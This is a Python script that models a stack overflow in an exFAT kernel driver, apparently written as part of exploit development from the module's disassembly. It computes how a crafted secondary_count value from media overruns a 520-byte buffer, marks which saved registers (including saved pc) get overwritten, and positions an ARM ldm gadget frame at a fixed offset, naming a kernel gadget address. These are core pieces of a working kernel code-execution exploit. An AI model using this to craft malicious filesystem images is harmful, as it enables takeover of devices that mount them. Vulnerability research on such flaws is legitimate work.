#!/usr/bin/env python3
"""
Model of the exFAT num_ext overflow, derived from exfat_core.ko
(sha256 9905f0dd...d48), disassembled this session.

Ground truth from the module, exfat_get_uni_name_from_ext_entry @0x1bc4:
    0x1bfc  ldrb r5, [r0, #1]              ; secondary_count, FROM MEDIA, unvalidated
    0x1c4c  mla  r5, r3(#0x1e), r5, r4     ; end  = dest + 30*n
    0x1c50  sub  r5, r5, #0x1e             ; end  = dest + 30*(n-1)
    0x1c6c  mov  r3, r4                    ; cursor starts at THIS element's slot
    0x1c70  add  r4, r4, #0x1e             ; the slot end, 30 B on each element
    0x1c78  ldrh r2, [r1, #2]!             ; UTF-16 unit from media
    0x1c7c  cmp  r2, #0                    ; a NUL unit ends this element
    0x1c80  strh r2, [r3], #2              ; store, no bound of its own
    0x1c88  cmp  r3, r4 ; bne              ; else run to the slot end
    0x1c90  strh r8, [r4]                  ; NUL at the slot end

So element i is written to dest + 30*i, for i = 0 .. n-2: n-1 elements, each a
30-byte slot, each cut short at its first NUL unit.  A slot at offset X is hit
iff X < 30*(n-1).  selfcheck.py asserts these words against the module.
"""
STRIDE      = 30      # 0x1e
DEST_SIZE   = 520     # documented caller buffer
GADGET_WORD = bytes.fromhex('e89ce79c')   # ldm ip,{r2,r3,r4,r7,r8,r9,sb,sl,sp,lr,pc}
FRAME_OFF   = 1420    # doc: ip = uniname + 1420; the frame that gadget reads starts here
# (FRAME_OFF was GADGET_OFF.  1420 is where the ldm's register frame sits in the
# overflow stream, not where the gadget instruction is: that lives in the kernel
# image at 0xc05455bc and is never part of the stream.)
GADGET_OFF  = FRAME_OFF   # kept so older imports still work

SLOTS = {520:'saved r4',524:'saved r5',528:'saved r6',532:'saved r7',
         536:'saved r8',540:'saved r9',544:'saved sl',548:'saved fp',
         552:'saved sp',556:'saved pc'}

def span(n):  return STRIDE*(n-1)

def hits(n, off):  return off < span(n)

def report(n, verbose=True):
    s = span(n)
    if verbose:
        print(f"secondary_count={n}  iterations={n-1}  span=+{s}  "
              f"past dest={s-DEST_SIZE}")
        for off in sorted(SLOTS):
            print(f"   +{off:4d} {SLOTS[off]:<9s} {'HIT' if hits(n,off) else '---'}")
        print(f"   ldm frame at +{FRAME_OFF}: "
              f"{'HIT' if hits(n,FRAME_OFF+39) else 'MISS'}")
    return s

if __name__ == '__main__':
    s = report(67)
    assert s == 1980
    assert hits(67,1423) and hits(67,556)
    print("\n[CHECK] n=67 -> span 1980; saved-pc +556 and the ldm frame +1420..+1459 both HIT")
    print("[CHECK] doc 5.1 agreed: 66 iterations, 1980 bytes spanned")
    print(f"[CHECK] the ldm frame occupies +{FRAME_OFF}..+{FRAME_OFF+39} of the stream; "
          f"stream ends at +{s}")
